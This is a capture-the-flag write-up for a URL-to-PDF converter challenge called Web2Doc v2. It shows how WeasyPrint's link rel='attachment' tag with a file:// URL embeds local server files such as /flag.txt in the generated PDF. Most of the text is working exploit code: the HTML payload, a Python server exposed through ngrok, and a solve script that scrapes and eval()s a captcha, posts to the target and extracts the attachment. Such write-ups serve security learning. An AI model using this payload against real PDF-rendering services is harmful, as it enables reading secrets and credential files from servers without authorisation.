## Challenge Description
> This is the same service as Web2Doc v1, but this time we have removed the /admin/flag endpoint. Can you still gain access to the secret contents of /flag.txt?

> Hint: You should solve Web2Doc v1 first.

> 52.59.124.14:5003 
---

### TL;DR

WeasyPrint 68.1 supports `<link rel="attachment" href="file://...">` to embed files in PDFs. We serve HTML with this tag via ngrok, submit to the converter, and extract the embedded `/flag.txt` from the PDF.

---

### Solution

### Payload HTML

```html
<!DOCTYPE html>
<html>
<head>
    <link rel="attachment" href="file:///flag.txt">
</head>
<body><h1>Document</h1></body>
</html>
```

### Quick Solve

```bash
# Terminal 1: Serve payload
python3 -c "
from http.server import HTTPServer, BaseHTTPRequestHandler
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(b'<!DOCTYPE html><html><head><link rel=\"attachment\" href=\"file:///flag.txt\"></head><body><h1>Doc</h1></body></html>')
    def log_message(self, *args): pass
HTTPServer(('', 8080), H).serve_forever()
"

# Terminal 2: Expose via ngrok
ngrok http 8080

# Terminal 3: Get your ngrok URL and use solve script
python3 solve_doc2.py https://YOUR_NGROK_URL.ngrok.io
```

---

### Automated Solve Script

### server_doc2.py

```python
#!/usr/bin/env python3
from http.server import HTTPServer, BaseHTTPRequestHandler
import sys

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        html = """<!DOCTYPE html>
<html>
<head>
    <link rel="attachment" href="file:///flag.txt">
</head>
<body><h1>Document</h1></body>
</html>"""
        self.send_response(200)
        self.send_header('Content-Type', 'text/html')
        self.end_headers()
        self.wfile.write(html.encode())
        print(f"[+] Served to {self.client_address[0]}")
    def log_message(self, *a): pass

port = int(sys.argv[1]) if len(sys.argv) > 1 else 8080
print(f"[*] Server: http://0.0.0.0:{port}")
print(f"[*] Expose: ngrok http {port}\n")
HTTPServer(('0.0.0.0', port), H).serve_forever()
```

### solve_doc2.py

```python
#!/usr/bin/env python3
import requests, subprocess, re, sys, os

TARGET = "http://52.59.124.14:5003"

def solve():
    s = requests.Session()
    
    # Solve captcha
    r = s.get(TARGET)
    expr = re.search(r'class="captcha-display">([^<]+)', r.text).group(1)
    answer = str(eval(expr))
    print(f"[*] Captcha: {expr} = {answer}")
    
    # Convert to PDF
    url = sys.argv[1]
    print(f"[*] Submitting: {url}")
    r = s.post(f"{TARGET}/convert", data={'url': url, 'captcha_answer': answer}, timeout=60)
    
    if b'%PDF' not in r.content[:4]:
        print("[!] Failed")
        return
    
    # Save and extract
    open('output.pdf', 'wb').write(r.content)
    print(f"[+] PDF: output.pdf ({len(r.content)} bytes)\n")
    
    subprocess.run(['pdfdetach', '-list', 'output.pdf'])
    subprocess.run(['pdfdetach', '-save', '1', '-o', 'flag.txt', 'output.pdf'])
    
    if os.path.exists('flag.txt'):
        flag = open('flag.txt').read()
        print(f"\n{'='*60}\n{flag}\n{'='*60}")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 solve_doc2.py <ngrok-url>")
        sys.exit(1)
    solve()
```

---


```bash
# Terminal 1
python3 server_doc2.py 8080

# Terminal 2
ngrok http 8080
# Copy URL: https://xxxx.ngrok.io

# Terminal 3
python3 solve_doc2.py https://xxxx.ngrok.io
```


1. **App validates top URL** → HTTPS ✓
2. **WeasyPrint fetches HTML** → `<link rel="attachment" href="file:///flag.txt">`
3. **File embedded in PDF** → No validation on sub-resources
4. **Extract with pdfdetach** → Flag!


>`ENO{weasy_pr1nt_can_h4v3_f1l3s_1n_PDF_att4chments!}`